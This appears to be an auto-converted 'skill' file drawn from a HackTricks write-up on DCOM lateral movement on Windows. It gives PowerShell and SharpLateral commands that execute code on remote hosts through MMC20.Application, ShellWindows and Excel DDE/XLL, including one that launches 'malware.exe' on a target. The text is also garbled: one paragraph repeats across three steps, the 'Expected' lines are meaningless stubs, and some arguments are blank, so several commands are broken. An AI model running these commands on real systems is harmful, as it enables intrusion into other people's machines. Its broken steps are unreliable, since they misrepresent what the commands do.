---
id: challenge-dcom-exec-0bceb6
name: DCOM Exec
description: For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command: The COM object, MMC Application Class (MMC20.Application), enables scripting of MMC snap-in operat
category: misc
triggers: [dcom exec, general, unknown, dcom, exec]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-7286b25b63bf
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# DCOM Exec

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-7286b25b63bf.json` (`TECH-85E67ECC5CB1C6AC`)
**Source validation:** `imported`

## When to use

- DCOM Exec
- general
- Unknown

## Steps

### 1. MMC20.Application

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command

```bash
Get-CimInstance Win32_DCOMApplication
```

**Expected:** [activator]::CreateInstance([type]::GetTypeFromProgID("", ""))

### 2. MMC20.Application (command 2)

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "{target_ip}"))
$com.Document.ActiveView | Get-Member
```

**Expected:** [activator]::CreateInstance([type]::GetTypeFromProgID("", ""))

### 3. MMC20.Application (command 3)

For more info about this technique chech the original post from https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/ Distributed Component Object Model (DCOM) objects present an interesting capability for network-based interactions with objects. Microsoft provides comprehensive documentation for both DCOM and Component Object Model (COM), accessible here for DCOM and here for COM.aspx). A list of DCOM applications can be retrieved using the PowerShell command

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "{target_ip}"))
$com | Get-Member

# Then just run something like:

ls \\{target_ip}\c$\Users
```

**Expected:** [activator]::CreateInstance([type]::GetTypeFromProgID("", ""))

### 4. ShellWindows

For ShellWindows, which lacks a ProgID, the .NET methods Type.GetTypeFromCLSID and Activator.CreateInstance facilitate object instantiation using its AppID. This process leverages OleView .NET to retrieve the CLSID for ShellWindows. Once instantiated, interaction is possible through the WindowsShell.Item method, leading to method invocation like Document.Application.ShellExecute. Example PowerShell commands were provided to instantiate the object and execute commands remotely:

```bash
$com = [Type]::GetTypeFromCLSID("", "")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.Item()
$item.Document.Application.ShellExecute("cmd.exe", "/c calc.exe", "c:\windows\system32", $null, 0)
```

### 5. Lateral Movement with Excel DCOM Objects

Lateral movement can be achieved by exploiting DCOM Excel objects. For detailed information, it's advisable to read the discussion on leveraging Excel DDE for lateral movement via DCOM at Cybereason's blog. The Empire project provides a PowerShell script, which demonstrates the utilization of Excel for remote code execution (RCE) by manipulating DCOM objects. Below are snippets from the script available on Empire's GitHub repository, showcasing different methods to abuse Excel for RCE:

```bash
# Detection of Office version
elseif ($Method -Match "DetectOffice") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $isx64 = [boolean]$obj.Application.ProductCode[21]
    Write-Host  $(If ($isx64) {"Office x64 detected"} Else {"Office x86 detected"})
}
# Registration of an XLL
elseif ($Method -Match "RegisterXLL") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $obj.Application.RegisterXLL("$DllPath")
}
# Execution of a command via Excel DDE
elseif ($Method -Match "ExcelDDE") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $Obj.DisplayAlerts = $false
    $Obj.DDEInitiate("cmd", "/c $Command")
}
```

### 6. Automation Tools for Lateral Movement

Two tools are highlighted for automating these techniques: Invoke-DCOM.ps1: A PowerShell script provided by the Empire project that simplifies the invocation of different methods for executing code on remote machines. This script is accessible at the Empire GitHub repository. SharpLateral: A tool designed for executing code remotely, which can be used with the command:

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

### 7. Automatic Tools

The Powershell script Invoke-DCOM.ps1 allows to easily invoke all the commented ways to execute code in other machines. You could also use SharpLateral:

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

## Placeholders to review

`MMC20`, `XLL`, `DDE`, `HOSTNAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
